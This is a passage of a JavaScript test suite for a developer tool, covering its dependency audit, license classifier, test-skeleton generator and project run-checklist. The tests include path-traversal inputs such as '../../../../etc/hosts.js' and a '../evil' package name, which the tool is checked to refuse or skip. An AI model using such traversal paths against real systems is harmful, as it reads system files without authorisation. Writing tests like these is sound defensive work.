    indexMod.buildProjectIndex(dpj)
    const rep = dep.dependencyAudit(dpj)
    if (typeof rep.verdict !== 'string' || rep.hasLockfile !== false) throw new Error('audit report shape wrong: ' + JSON.stringify(rep))
    if (!rep.findings.some((x) => x.kind === 'unused' && x.package === 'ghost-lib')) throw new Error('ghost-lib should be unused: ' + JSON.stringify(rep.findings))
    if (!rep.findings.some((x) => x.kind === 'phantom' && x.package === 'not-declared')) throw new Error('not-declared should be a phantom: ' + JSON.stringify(rep.findings))
    if (rep.findings.some((x) => x.kind === 'unused' && x.package === 'used-lib')) throw new Error('used-lib IS imported — must not be unused')
    // A Bun binary lockfile (bun.lockb) counts as a lockfile → no false "No lockfile".
    fs.writeFileSync(path.join(dpj, 'bun.lockb'), Buffer.from([0, 1, 2, 3]))
    const repBun = dep.dependencyAudit(dpj)
    if (!repBun.hasLockfile || repBun.findings.some((x) => x.kind === 'no-lockfile')) throw new Error('bun.lockb must be detected as a lockfile: ' + JSON.stringify(repBun.findings.map((f) => f.kind)))
    // Wave 15: typosquat is a CURATED blocklist of real supply-chain typos — a gentle question, and
    // NEVER fired for a legitimate package that merely resembles a popular one.
    const ft = dep.analyzeManifest(JSON.stringify({ dependencies: { expres: '1.0.0', loadash: '1.0.0', preact: '10', react: '18', nuxt: '^3', vuex: '^4', vike: '^0.4', vest: '^5' } }), '{}', new Set())
    if (!ft.some((x) => x.kind === 'typosquat' && x.package === 'expres' && /express/.test(x.message))) throw new Error('expres should be a typosquat of express')
    if (!ft.some((x) => x.kind === 'typosquat' && x.package === 'loadash')) throw new Error('loadash should be a typosquat of lodash')
    // Real, mainstream packages that are ONE EDIT from a popular name must NEVER be accused (nuxt≈next,
    // vuex≈vue, vike≈vite, vest≈jest, preact≈react) — the whole reason we use a curated list, not edit-distance.
    for (const legit of ['preact', 'react', 'nuxt', 'vuex', 'vike', 'vest'])
      if (ft.some((x) => x.kind === 'typosquat' && x.package === legit)) throw new Error('a legitimate package (' + legit + ') must NOT be typosquat-flagged')
    // Heavyweight (deps only) + overlap (once per group when 2+ present).
    const fh = dep.analyzeManifest(JSON.stringify({ dependencies: { moment: '2', dayjs: '1' } }), '{}', new Set(['moment', 'dayjs']))
    if (!fh.some((x) => x.kind === 'heavyweight' && x.package === 'moment')) throw new Error('moment should be heavyweight')
    if (fh.filter((x) => x.kind === 'overlap').length !== 1) throw new Error('moment+dayjs should be exactly ONE overlap: ' + JSON.stringify(fh.filter((x) => x.kind === 'overlap')))
    // moment in devDeps → NOT heavyweight (deps-only); a single date lib → no overlap.
    const fd = dep.analyzeManifest(JSON.stringify({ devDependencies: { moment: '2' } }), '{}', new Set(['moment']))
    if (fd.some((x) => x.kind === 'heavyweight')) throw new Error('moment in devDeps must not be heavyweight')
    if (fd.some((x) => x.kind === 'overlap')) throw new Error('a single date lib must not be an overlap')
    // Honesty guardrail extends to the new wording (no CVE/vulnerable/out-of-date/malware).
    for (const f of [...ft, ...fh]) if (/\bCVE\b|vulnerab|out of date|malware/i.test(f.message)) throw new Error('new dependency wording over-claims a threat: ' + f.message)
    return 'unpinned/duplicate/unused/phantom/lockfile + typosquat(safe)/heavyweight(deps)/overlap(once); honest; malformed ok'
  })

  await step('Dependency Health licenses: offline copyleft/missing from node_modules; OR-with-permissive spared; silent without node_modules; advisory only', async () => {
    const dep = require(path.join(WORKDIR, 'main', 'dependency.js'))
    const indexMod = require(path.join(WORKDIR, 'main', 'index-service.js'))
    const { buildActionPlan, depInstallBreakers, buildShipReadiness, fixInstruction } = require(path.join(WORKDIR, 'shared', 'actionplan.js'))
    // --- pure classifier: SPDX expressions + legacy shapes ---
    const lvl = (x) => dep.classifyLicense(x)
    const want = (x, l) => { if (lvl(x) !== l) throw new Error(`classifyLicense(${JSON.stringify(x)}) should be ${l}, got ${lvl(x)}`) }
    for (const x of ['GPL-3.0', 'GPL-2.0-or-later', 'AGPL-3.0-only', 'SSPL-1.0', 'GNU General Public License v3', 'GPL-3.0 OR Commercial', 'MIT AND GPL-2.0', '(MIT OR Apache-2.0) AND AGPL-3.0']) want(x, 'strong')
    for (const x of ['LGPL-2.1', 'LGPL-3.0-or-later', 'MPL-2.0', 'EPL-2.0', 'GPL-2.0-only WITH Classpath-exception-2.0', 'LGPL-3.0 OR GPL-3.0']) want(x, 'weak')
    for (const x of ['MIT', 'ISC', 'Apache-2.0', 'BSD-3-Clause', 'Unlicense', '(GPL-3.0 OR MIT)', 'MIT OR GPL-2.0-only', 'Dual MIT/GPL', 'Apache 2.0', '(LGPL-2.1 OR MIT) AND BSD-2-Clause']) want(x, 'permissive')
    for (const x of [null, undefined, '', '   ', 'UNLICENSED', 'unlicensed']) want(x, 'missing')
    for (const x of ['SEE LICENSE IN LICENSE.txt', 'Custom-Proprietary', ')(', 'OR OR']) want(x, 'unknown') // never guess
    // declaredLicense: string / legacy {type} object / legacy "licenses" array (a list = a choice).
    if (dep.declaredLicense({ license: { type: 'GPL-3.0', url: 'x' } }) !== 'GPL-3.0') throw new Error('legacy {type} license object must be read')
    if (lvl(dep.declaredLicense({ licenses: [{ type: 'MIT' }, { type: 'GPL-2.0' }] })) !== 'permissive') throw new Error('legacy licenses array with a permissive option must not be flagged')
    if (lvl(dep.declaredLicense({ licenses: [{ type: 'GPL-2.0', url: 'u' }] })) !== 'strong') throw new Error('legacy licenses array [GPL] must be strong')
    if (dep.declaredLicense({}) !== null || dep.declaredLicense(null) !== null || dep.declaredLicense({ license: 42 }) !== null) throw new Error('no declared license → null')
    // licenseFinding: malformed json → null (no throw); permissive → null.
    if (dep.licenseFinding('x', '{ nope') !== null || dep.licenseFinding('x', '[]') !== null || dep.licenseFinding('x', 'null') !== null) throw new Error('malformed installed package.json must yield no finding')
    if (dep.licenseFinding('x', JSON.stringify({ license: 'MIT' })) !== null) throw new Error('MIT must not be flagged')

    // --- end-to-end over a real fixture ---
    const lp = path.join(WORKDIR, 'licproj')
    fs.mkdirSync(path.join(lp, 'src'), { recursive: true })
    const deps = { 'gpl-lib': '1.0.0', 'agpl-lib': '1.0.0', 'lgpl-lib': '1.0.0', 'mpl-lib': '1.0.0', 'mit-lib': '1.0.0', 'dual-lib': '1.0.0', '@scope/gpl-scoped': '1.0.0', 'nolic-lib': '1.0.0', 'unlicensed-lib': '1.0.0', 'legacy-obj': '1.0.0', 'legacy-arr': '1.0.0', 'broken-lib': '1.0.0', 'not-installed': '1.0.0', 'custom-lib': '1.0.0', 'local-lib': 'file:../local-lib', '../evil': '1.0.0' }
    const used = Object.keys(deps).filter((n) => !n.startsWith('.'))
    fs.writeFileSync(path.join(lp, 'package.json'), JSON.stringify({ dependencies: deps, devDependencies: { 'dev-gpl': '1.0.0' } }))
    fs.writeFileSync(path.join(lp, 'package-lock.json'), '{"lockfileVersion":3}')
    fs.writeFileSync(path.join(lp, 'src/app.js'), used.map((n, i) => `const m${i} = require('${n}')`).join('\n') + "\nconst d = require('dev-gpl')\nmodule.exports = {}\n")
    indexMod.buildProjectIndex(lp)
    // 1) NO node_modules → nothing at all is said about licenses (never guess).
    const before = dep.dependencyAudit(lp)
    if (before.findings.some((f) => /^license-/.test(f.kind))) throw new Error('no node_modules → must say NOTHING about licenses: ' + JSON.stringify(before.findings))
    if (before.licensesChecked !== null) throw new Error('no node_modules → licensesChecked must be null, got ' + before.licensesChecked)
    if (/licen/i.test(before.verdict)) throw new Error('verdict must not mention licenses when they were not checked')
    // 2) install fixtures
    const inst = (name, body) => { const d = path.join(lp, 'node_modules', name); fs.mkdirSync(d, { recursive: true }); fs.writeFileSync(path.join(d, 'package.json'), typeof body === 'string' ? body : JSON.stringify({ name, version: '1.0.0', ...body })) }
    inst('gpl-lib', { license: 'GPL-3.0-or-later' })
    inst('agpl-lib', { license: 'AGPL-3.0' })
    inst('lgpl-lib', { license: 'LGPL-2.1' })
    inst('mpl-lib', { license: 'MPL-2.0' })
    inst('mit-lib', { license: 'MIT' })
    inst('dual-lib', { license: '(GPL-3.0 OR MIT)' })
    inst('@scope/gpl-scoped', { license: 'GPL-2.0' })
    inst('nolic-lib', {})
    inst('unlicensed-lib', { license: 'UNLICENSED' })
    inst('legacy-obj', { license: { type: 'AGPL-3.0', url: 'https://example.invalid' } })
    inst('legacy-arr', { licenses: [{ type: 'GPL-2.0' }, { type: 'MIT' }] })
    inst('broken-lib', '{ this is not json')
    inst('custom-lib', { license: 'SEE LICENSE IN LICENSE.md' })
    inst('local-lib', { license: 'GPL-3.0' }) // file: spec = the user's own package → skipped
    inst('dev-gpl', { license: 'GPL-3.0' }) // devDependency = a build tool, not shipped → skipped
    fs.writeFileSync(path.join(lp, 'evil-marker.json'), '{}')
    const rep = dep.dependencyAudit(lp)
    const lic = rep.findings.filter((f) => /^license-/.test(f.kind))
    const get = (n) => lic.filter((f) => f.package === n)
    const expectOne = (n, kind, sev) => { const g = get(n); if (g.length !== 1 || g[0].kind !== kind || g[0].severity !== sev) throw new Error(`${n} should be ONE ${kind}/${sev}: ` + JSON.stringify(g)) }
    expectOne('gpl-lib', 'license-copyleft', 'medium')
    expectOne('agpl-lib', 'license-copyleft', 'medium')
    expectOne('@scope/gpl-scoped', 'license-copyleft', 'medium')
    expectOne('legacy-obj', 'license-copyleft', 'medium')
    expectOne('lgpl-lib', 'license-copyleft', 'low')
    expectOne('mpl-lib', 'license-copyleft', 'low')
    expectOne('nolic-lib', 'license-missing', 'low')
    expectOne('unlicensed-lib', 'license-missing', 'low')
    for (const quiet of ['mit-lib', 'dual-lib', 'legacy-arr', 'broken-lib', 'not-installed', 'custom-lib', 'local-lib', 'dev-gpl', '../evil'])
      if (get(quiet).length) throw new Error(quiet + ' must NOT get a license finding: ' + JSON.stringify(get(quiet)))
    if (lic.length !== 8) throw new Error('expected exactly 8 license findings, got ' + lic.length + ': ' + JSON.stringify(lic.map((f) => f.package)))
    if (rep.licensesChecked !== 13) throw new Error('licensesChecked should count the 13 installed direct deps actually read, got ' + rep.licensesChecked)
    // Wording: plain + advisory. Copyleft says "sharing conditions; check before selling a closed product".
    for (const f of lic) {
      if (/illegal|violat|unlawful|infring|lawsuit|sue[ds]?\b|must not use|forbidden|\bCVE\b|vulnerab|malware/i.test(f.message)) throw new Error('license wording must be advisory, never an accusation: ' + f.message)
      if (f.kind === 'license-copyleft' && !/sharing conditions.*check before selling a closed product/.test(f.message)) throw new Error('copyleft wording off: ' + f.message)
      if (f.kind === 'license-missing' && !/check/i.test(f.message)) throw new Error('missing-license wording off: ' + f.message)
    }
    if (!/GPL-3\.0-or-later/.test(get('gpl-lib')[0].message)) throw new Error('the declared license should be quoted so the user can look it up')
    // Sorted with the rest: medium license notes come before low ones.
    const sev = rep.findings.map((f) => ({ high: 3, medium: 2, low: 1 })[f.severity])
    if (sev.some((v, i) => i && v > sev[i - 1])) throw new Error('findings must stay sorted by severity after licenses are merged in')
    // License notes are never "could break an install" and never high.
    if (lic.some((f) => f.severity === 'high')) throw new Error('a license note must never be high severity')
    if (/could break an install/.test(rep.verdict)) throw new Error('license notes must not be worded as install-breakers: ' + rep.verdict)
    // A long/odd license string is bounded and stripped of markup/control characters.
    const odd = dep.licenseFinding('odd', JSON.stringify({ license: 'GPL-3.0 ' + '<b>"x"</b>\n'.repeat(60) }))
    if (!odd || odd.message.length > 320 || /[<>\n]/.test(odd.message)) throw new Error('license label must be bounded + sanitised: ' + (odd && odd.message.length))
    // Bounded: only the first 400 direct deps are read.
    const many = {}
    for (let i = 0; i < 450; i++) many['bulk-' + i] = '1.0.0'
    const bp = path.join(WORKDIR, 'licbulk')
    for (const n of Object.keys(many)) { const d = path.join(bp, 'node_modules', n); fs.mkdirSync(d, { recursive: true }); fs.writeFileSync(path.join(d, 'package.json'), '{"license":"GPL-3.0"}') }
    const bulk = dep.licenseFindings(bp, JSON.stringify({ dependencies: many }))
    if (bulk.checked !== 400 || bulk.findings.length !== 400) throw new Error('license read must be capped at 400 packages: ' + bulk.checked)
    if (dep.licenseFindings(bp, '{ nope').findings.length !== 0) throw new Error('malformed root manifest must not throw')

    // --- Action Plan: license notes are advisory, never install-breakers, never a "tidy" item ---
    const licOnly = { ok: false, verdict: '', depCount: 2, hasLockfile: true, findings: lic }
    if (depInstallBreakers(licOnly).length !== 0) throw new Error('license findings must never be install-breakers')
    const plan = buildActionPlan({ dependency: licOnly })
    const item = plan.items.find((i) => i.kind === 'deps')
    if (!item || !/licens/i.test(item.title) || item.severity === 'high' || item.severity === 'critical') throw new Error('license-only report → a non-blocking "Check package licenses" item: ' + JSON.stringify(item))
    if (/tidy|install/i.test(item.title + item.detail)) throw new Error('license item must not describe tidy/install work: ' + JSON.stringify(item))
    const cleanSec = { ok: true, verdict: '', findings: [], filesScanned: 1 }
    const sig = { security: cleanSec, dependency: licOnly }
    if (buildShipReadiness(buildActionPlan(sig), sig).band === 'red') throw new Error('license notes alone must never turn Ship-Readiness RED')
    const ins = fixInstruction(item, sig)
    if (!/licens/i.test(ins) || !/without asking/i.test(ins) || /never imported|Generate a lockfile|wildcard/i.test(ins)) throw new Error('license item must seed a license-review instruction: ' + ins)
    // --- reviewer regressions (each reproduced on a fixture before the fix) ---
    // One-word legacy choices ("MIT/GPL") offer a permissive option → not flagged; a URL is not a choice list.
    for (const x of ['MIT/GPL', 'GPL/MIT', 'MIT,GPL', 'MIT/GPL-3.0/Commercial']) want(x, 'permissive')
    want('GPL-2.0/GPL-3.0', 'strong'); want('http://www.gnu.org/licenses/gpl-3.0.html', 'strong'); want('http://www.gnu.org/licenses/lgpl.html', 'weak')
    // "Lesser GPL" is the LGPL (low), never the full GPL; bare "EPL" is recognised.
    want('GNU Lesser GPL v3', 'weak'); want('EPL', 'weak'); want('EPL 2.0', 'weak')
    // A byte-order mark must not hide a declared license.
    const bom = dep.licenseFinding('bom', '\ufeff{"license":"GPL-3.0"}')
    if (!bom || bom.kind !== 'license-copyleft') throw new Error('a BOM-prefixed package.json must still be read: ' + JSON.stringify(bom))
    // No "license" field but a LICENSE file ships with the package → it DOES state terms: say nothing.
    // (UNLICENSED stays flagged even with a file; no field and no file stays flagged.)
    const fp = path.join(WORKDIR, 'licfile')
    const inst2 = (name, body, file) => { const d = path.join(fp, 'node_modules', name); fs.mkdirSync(d, { recursive: true }); fs.writeFileSync(path.join(d, 'package.json'), JSON.stringify(body)); if (file) fs.writeFileSync(path.join(d, file), 'MIT License') }
    inst2('file-upper', {}, 'LICENSE'); inst2('file-md', {}, 'license.md'); inst2('file-copying', {}, 'COPYING'); inst2('file-none', {}); inst2('file-unlic', { license: 'UNLICENSED' }, 'LICENSE'); inst2('file-other', {}, 'licensing-notes-not-a-license.txt')
    const fr = dep.licenseFindings(fp, JSON.stringify({ dependencies: { 'file-upper': '1', 'file-md': '1', 'file-copying': '1', 'file-none': '1', 'file-unlic': '1', 'file-other': '1' } }))
    const flagged = fr.findings.map((f) => f.package).sort().join(',')
    if (flagged !== 'file-none,file-other,file-unlic') throw new Error('a package that ships a LICENSE file must not be called unlicensed; got: ' + flagged)
    if (fr.checked !== 6) throw new Error('all 6 installed packages should count as checked, got ' + fr.checked)
    // Mixed report: the "Tidy" item must not count license notes as tidy work.
    const mixed = { ok: false, verdict: '', depCount: 3, hasLockfile: true, findings: [{ severity: 'low', kind: 'unused', package: 'u', message: 'm' }, ...lic] }
    const tidy = buildActionPlan({ dependency: mixed }).items.find((i) => i.kind === 'deps')
    if (!tidy || !/tidy/i.test(tidy.title) || !/^1 dependency note\b/.test(tidy.detail)) throw new Error('mixed report → Tidy item counting ONLY the non-license note: ' + JSON.stringify(tidy))
    if (depInstallBreakers(mixed).length !== 0) throw new Error('mixed report: license notes must never be install-breakers')
    return '8 findings on fixture (GPL/AGPL medium, LGPL/MPL low, missing/UNLICENSED low); OR-MIT, legacy array, custom, broken, dev, local, uninstalled all silent; no node_modules → silent; capped at 400; plan item advisory; MIT/GPL one-word choice spared; LICENSE file → silent; BOM read; tidy count excludes license notes'
  })

  await step('Generate tests: deterministic *.test skeleton (right runner/import/TODO; never overwrites)', async () => {
    const tg = require(path.join(WORKDIR, 'main', 'testgen.js'))
    const indexMod = require(path.join(WORKDIR, 'main', 'index-service.js'))
    // exportedNames: only actually-exported names (never a non-exported top-level → broken import).
    if (JSON.stringify(tg.exportedNames('function priv() {}\nexport function add() {}\nconst x = 1\nexport const y = 2\n').sort()) !== JSON.stringify(['add', 'y'])) throw new Error('exportedNames must return ONLY exported symbols')
    // Pure buildTestSkeleton — plain inputs, no fs, no model.
    const vs = tg.buildTestSkeleton('src/math.js', ['add', 'sub'], { runner: 'vitest', quote: "'", semi: ';' })
    if (vs.path !== 'src/math.test.js') throw new Error('test path wrong: ' + vs.path)
    if (!/import \{ describe, it, expect \} from 'vitest';/.test(vs.content)) throw new Error('vitest import missing: ' + vs.content)
    if (!/import \{ add, sub \} from '\.\/math';/.test(vs.content)) throw new Error('named sibling import wrong: ' + vs.content)
    if (!/expect\(add\)\.toBeDefined\(\);/.test(vs.content) || !/TODO/.test(vs.content)) throw new Error('skeleton missing real smoke assert + TODO: ' + vs.content)
    // node:test runner + NO named exports → namespace smoke import + TS ext.
    const ns = tg.buildTestSkeleton('lib/foo.ts', [], { runner: 'node', quote: '"', semi: '' })
    if (!/import \{ describe, it \} from "node:test"/.test(ns.content) || !/import assert from "node:assert"/.test(ns.content)) throw new Error('node runner header wrong: ' + ns.content)
    if (!/import \* as foo from "\.\/foo"/.test(ns.content) || !/assert\.notStrictEqual\(foo, undefined\)/.test(ns.content)) throw new Error('namespace import / node assert wrong: ' + ns.content)
    if (ns.path !== 'lib/foo.test.ts') throw new Error('ts test path wrong: ' + ns.path)
    // A filename starting with a digit must still yield a VALID JS identifier for the namespace import.
    const dig = tg.buildTestSkeleton('src/3d.js', [], { runner: 'vitest', quote: "'", semi: ';' })
    if (!/import \* as [A-Za-z_$]/.test(dig.content)) throw new Error('namespace identifier must be a valid JS identifier (no leading digit): ' + dig.content)

    // End-to-end scaffoldTest: real project, vitest devDep, real source → correct skeleton.
    const tgp = path.join(WORKDIR, 'testgenproj')
    fs.mkdirSync(path.join(tgp, 'src'), { recursive: true })
    fs.writeFileSync(path.join(tgp, 'package.json'), JSON.stringify({ devDependencies: { vitest: '^1' } }))
    fs.writeFileSync(path.join(tgp, 'src/math.js'), 'export function add(a, b) { return a + b }\nexport function sub(a, b) { return a - b }\n')
    indexMod.buildProjectIndex(tgp)
    const sc = tg.scaffoldTest(tgp, 'src/math.js')
    if ('error' in sc) throw new Error('scaffold failed: ' + sc.error)
    if (sc.path !== 'src/math.test.js' || !/from 'vitest'/.test(sc.content) || !/add/.test(sc.content)) throw new Error('e2e skeleton wrong: ' + JSON.stringify(sc))
    // Refuses to overwrite an existing test, and refuses a test file as input.
    fs.writeFileSync(path.join(tgp, 'src/exists.js'), 'export const x = 1\n')
    fs.writeFileSync(path.join(tgp, 'src/exists.test.js'), '// already here\n')
    if (!('error' in tg.scaffoldTest(tgp, 'src/exists.js'))) throw new Error('must refuse to overwrite an existing test')
    if (!('error' in tg.scaffoldTest(tgp, 'src/math.test.js'))) throw new Error('must refuse a test file as the source')
    // Traversal read is blocked (fsService.readFile → safeResolve).
    if (!('error' in tg.scaffoldTest(tgp, '../../../../etc/hosts.js'))) throw new Error('must refuse a traversal source path')
    // A node smoke check uses !== undefined (assert.notStrictEqual), not truthiness — so `export const n = 0` passes.
    const zeroTest = tg.buildTestSkeleton('src/z.js', ['n'], { runner: 'node', quote: "'", semi: '' })
    if (/assert\.ok\(/.test(zeroTest.content) || !/assert\.notStrictEqual\(n, undefined\)/.test(zeroTest.content)) throw new Error('node smoke check must be !== undefined, not truthy: ' + zeroTest.content)
    return 'pure skeleton (vitest/node · named/default import · TODO+real-smoke-assert); e2e picks vitest; refuses overwrite + test-input'
  })

  await step('Run Doctor: install/env/db/start checklist; phantom=blocker; .env downgrades env; static ok; e2e', async () => {
    const { buildRunbook } = require(path.join(WORKDIR, 'shared', 'runbook.js'))
    // Full case: phantom (imported-undeclared) dep blocks; missing env (no .env) → setup; db; dev script.
    const rb = buildRunbook({ packageManager: 'pnpm', hasPackageJson: true, hasLockfile: true, scripts: { dev: 'vite' }, phantomPackages: ['left-pad'], missingEnv: ['DATABASE_URL', 'API_KEY'], hasEnvFile: false, hasEnvExample: true, dbModels: 2, isStaticHtml: false, partial: false })
    if (rb.ready !== 'blocked') throw new Error('a phantom (missing) package must block: ' + rb.ready)
    if (!rb.steps.some((s) => s.kind === 'install' && s.severity === 'blocker' && /left-pad/.test(s.detail))) throw new Error('phantom install blocker missing')
    if (!rb.steps.some((s) => s.kind === 'install' && s.command === 'pnpm install')) throw new Error('install command missing')
    const env = rb.steps.find((s) => s.kind === 'env')
    if (!env || !/DATABASE_URL/.test(env.detail) || env.severity !== 'setup') throw new Error('env setup step wrong: ' + JSON.stringify(env))
    if (!rb.steps.some((s) => s.kind === 'db')) throw new Error('db step missing')
    if (!rb.steps.some((s) => s.kind === 'start' && s.command === 'pnpm run dev')) throw new Error('start command missing')
    // A present .env DOWNGRADES the env item from a blocker to a calm "double-check".
    const rb2 = buildRunbook({ hasPackageJson: true, hasLockfile: true, scripts: {}, phantomPackages: [], missingEnv: ['API_KEY'], hasEnvFile: true, hasEnvExample: false, dbModels: 0, isStaticHtml: false, partial: false })
    const env2 = rb2.steps.find((s) => s.kind === 'env')
    if (!env2 || env2.severity !== 'info' || !/double-check/i.test(env2.detail)) throw new Error('.env present should downgrade env to info: ' + JSON.stringify(env2))
    if (rb2.ready === 'blocked') throw new Error('no phantom → not blocked')
    // Static site → just open index.html.
    const rb3 = buildRunbook({ hasPackageJson: false, hasLockfile: false, scripts: {}, phantomPackages: [], missingEnv: [], hasEnvFile: false, hasEnvExample: false, dbModels: 0, isStaticHtml: true, partial: false })
    if (rb3.ready !== 'ready' || !rb3.steps.some((s) => /index\.html/.test(s.detail))) throw new Error('static site runbook wrong: ' + JSON.stringify(rb3))
    // partial passes through; empty inputs never throw.
    if (buildRunbook({ hasPackageJson: true, hasLockfile: true, scripts: {}, phantomPackages: [], missingEnv: [], hasEnvFile: false, hasEnvExample: false, dbModels: 0, isStaticHtml: false, partial: true }).partial !== true) throw new Error('partial must pass through')

    // End-to-end runbook(root): a real project folds to a non-throwing runbook with a start step.
    const rp = path.join(WORKDIR, 'runproj')
    fs.mkdirSync(rp, { recursive: true })
    fs.writeFileSync(path.join(rp, 'package.json'), JSON.stringify({ scripts: { dev: 'vite' }, dependencies: {} }))
    fs.writeFileSync(path.join(rp, 'package-lock.json'), '{}')
    const rbMod = require(path.join(WORKDIR, 'main', 'runbook.js'))
    const indexMod = require(path.join(WORKDIR, 'main', 'index-service.js'))
    indexMod.buildProjectIndex(rp)
    const live = await rbMod.runbook(rp)
    if (typeof live.verdict !== 'string' || !live.steps.some((s) => s.kind === 'start')) throw new Error('e2e runbook wrong: ' + JSON.stringify(live))
    // An unknown project (no package.json, not static) must NOT report a green "ready".
    const unknown = buildRunbook({ hasPackageJson: false, hasLockfile: false, scripts: {}, phantomPackages: [], missingEnv: [], hasEnvFile: false, hasEnvExample: false, dbModels: 0, isStaticHtml: false, partial: false })
    if (unknown.ready === 'ready' || !/README|Couldn't work out/i.test(unknown.verdict)) throw new Error('unknown project must not be "ready": ' + JSON.stringify(unknown))
    // A broken package.json is still a JS app (install step present), not misread as static.
    const bp = path.join(WORKDIR, 'runbroken')
    fs.mkdirSync(bp, { recursive: true })
    fs.writeFileSync(path.join(bp, 'package.json'), '{ not valid json')
    indexMod.buildProjectIndex(bp)
    const brokenRb = await rbMod.runbook(bp)
    if (!brokenRb.steps.some((s) => s.kind === 'install')) throw new Error('a broken package.json must still yield an install step (not misdiagnosed as static): ' + JSON.stringify(brokenRb))

    // Wave 15: Python stack. requirements + main.py → pip install + a GUESSED start (never THE command).
    const py = buildRunbook({ hasPackageJson: false, hasLockfile: false, scripts: {}, phantomPackages: [], missingEnv: [], hasEnvFile: false, hasEnvExample: false, dbModels: 0, isStaticHtml: false, partial: false, hasRequirementsTxt: true, pythonEntry: 'main.py', pythonPackageManager: 'pip' })
    if (!py.steps.some((s) => s.kind === 'install' && s.command === 'pip install -r requirements.txt')) throw new Error('python install command missing: ' + JSON.stringify(py.steps))
    const pyStart = py.steps.find((s) => s.kind === 'start')
    if (!pyStart || pyStart.command !== 'python main.py' || pyStart.guess !== true) throw new Error('python start must be a guessed command: ' + JSON.stringify(pyStart))
    if (py.ready !== 'setup-needed' || /python main\.py/.test(py.verdict)) throw new Error('a GUESS must NOT be presented as THE command in the verdict: ' + JSON.stringify({ ready: py.ready, verdict: py.verdict }))
    // Regression (Wave 15 review): a BARE script (main.py, NO requirements/pyproject) has ONLY a guessed
    // start and no setup steps — it must NOT read as a confident green "ready"/"Looks ready to run.".
    const bare = buildRunbook({ hasPackageJson: false, hasLockfile: false, scripts: {}, phantomPackages: [], missingEnv: [], hasEnvFile: false, hasEnvExample: false, dbModels: 0, isStaticHtml: false, partial: false, pythonEntry: 'main.py', pythonPackageManager: 'pip' })
    if (bare.ready === 'ready' || /Looks ready/.test(bare.verdict)) throw new Error('a bare guessed-only Python script must NOT be a green "ready": ' + JSON.stringify({ ready: bare.ready, verdict: bare.verdict }))
    if (!/best guess/i.test(bare.verdict) || !/README/i.test(bare.verdict)) throw new Error('a guess-only verdict must hedge (best guess + README): ' + bare.verdict)
    // Django manage.py → runserver; poetry pyproject → poetry install; no entry → README, not ready.
    if (!buildRunbook({ hasPackageJson: false, hasLockfile: false, scripts: {}, phantomPackages: [], missingEnv: [], hasEnvFile: false, hasEnvExample: false, dbModels: 0, isStaticHtml: false, partial: false, hasRequirementsTxt: true, pythonEntry: 'manage.py', pythonFrameworks: ['Django'] }).steps.some((s) => s.command === 'python manage.py runserver')) throw new Error('Django should get manage.py runserver')
    if (!buildRunbook({ hasPackageJson: false, hasLockfile: false, scripts: {}, phantomPackages: [], missingEnv: [], hasEnvFile: false, hasEnvExample: false, dbModels: 0, isStaticHtml: false, partial: false, hasPyproject: true, pythonPackageManager: 'poetry' }).steps.some((s) => s.command === 'poetry install')) throw new Error('poetry project should get poetry install')
    const noEntry = buildRunbook({ hasPackageJson: false, hasLockfile: false, scripts: {}, phantomPackages: [], missingEnv: [], hasEnvFile: false, hasEnvExample: false, dbModels: 0, isStaticHtml: false, partial: false, hasRequirementsTxt: true, pythonPackageManager: 'pip' })
    if (noEntry.ready === 'ready' || noEntry.steps.some((s) => s.kind === 'start' && s.command)) throw new Error('python with no entry: start has no command + not ready: ' + JSON.stringify(noEntry))
    // A JS+Python repo stays Node-primary: npm install, NO pip step.
    const mixed = buildRunbook({ hasPackageJson: true, hasLockfile: true, scripts: { dev: 'vite' }, phantomPackages: [], missingEnv: [], hasEnvFile: false, hasEnvExample: false, dbModels: 0, isStaticHtml: false, partial: false, hasRequirementsTxt: true, pythonEntry: 'main.py' })
    if (mixed.steps.some((s) => /pip install/.test(s.command || ''))) throw new Error('a package.json repo must stay Node-primary (no pip step)')
    // e2e: a real Python project folds to pip install + a python start.
    const pyp = path.join(WORKDIR, 'pyproj')
    fs.mkdirSync(pyp, { recursive: true })
    fs.writeFileSync(path.join(pyp, 'requirements.txt'), 'flask==3.0\n')
    fs.writeFileSync(path.join(pyp, 'main.py'), 'print("hi")\n')
    indexMod.buildProjectIndex(pyp)
    const pyLive = await rbMod.runbook(pyp)
    if (!pyLive.steps.some((s) => /pip install/.test(s.command || '')) || !pyLive.steps.some((s) => s.kind === 'start' && /python/.test(s.command || ''))) throw new Error('e2e python runbook wrong: ' + JSON.stringify(pyLive))
    return 'phantom=blocker; env; db; node start; static; unknown≠ready; broken=JS; PYTHON pip+guessed-start(never THE cmd)/django/poetry/no-entry; node-primary mixed; e2e'
  })

  await step('Run Doctor (more stacks): Go/Rust/PHP/Ruby/Java/.NET/compose-only; guesses never green; Node-primary kept; e2e', async () => {
    const { buildRunbook } = require(path.join(WORKDIR, 'shared', 'runbook.js'))
    const base = { hasPackageJson: false, hasLockfile: false, scripts: {}, phantomPackages: [], missingEnv: [], hasEnvFile: false, hasEnvExample: false, dbModels: 0, isStaticHtml: false, partial: false }
    const rb = (extra) => buildRunbook({ ...base, ...extra })
    const cmds = (r) => r.steps.map((s) => s.command).filter(Boolean)
    const startOf = (r) => r.steps.find((s) => s.kind === 'start' && s.command)
    // A SURE start: exact install + start commands, not a guess, verdict names the command, and it is
    // never a green "ready" (there is always an install step first).
    const sure = (name, r, install, start) => {
      const st = startOf(r)
      if (!cmds(r).includes(install)) throw new Error(name + ': install command ' + install + ' missing: ' + JSON.stringify(r.steps))
      if (!st || st.command !== start || st.guess) throw new Error(name + ': start must be the sure command ' + start + ': ' + JSON.stringify(st))
      if (r.ready !== 'setup-needed' || !r.verdict.includes('run ' + start)) throw new Error(name + ': verdict/ready wrong: ' + JSON.stringify({ ready: r.ready, verdict: r.verdict }))
    }
    // A GUESSED start: flagged guess, hedged wording, never green, and the verdict never states it as THE command.
    const guessed = (name, r, start) => {
      const st = startOf(r)
      if (!st || st.command !== start || st.guess !== true) throw new Error(name + ': start must be a GUESS ' + start + ': ' + JSON.stringify(st))
      if (!/guess/i.test(st.title + st.detail) || !/README/.test(st.detail)) throw new Error(name + ': a guess must say so and point at the README: ' + JSON.stringify(st))
      if (r.ready === 'ready' || /Looks ready/.test(r.verdict) || r.verdict.includes('run ' + start + '.')) throw new Error(name + ': a guess must not read as ready/THE command: ' + JSON.stringify({ ready: r.ready, verdict: r.verdict }))
    }
    // No start command at all: says so, not green.
    const noStart = (name, r) => {
      if (startOf(r) || r.ready === 'ready' || !/README/.test(r.verdict)) throw new Error(name + ': must have no start command, not be ready, and point at the README: ' + JSON.stringify(r))
    }

    // Go
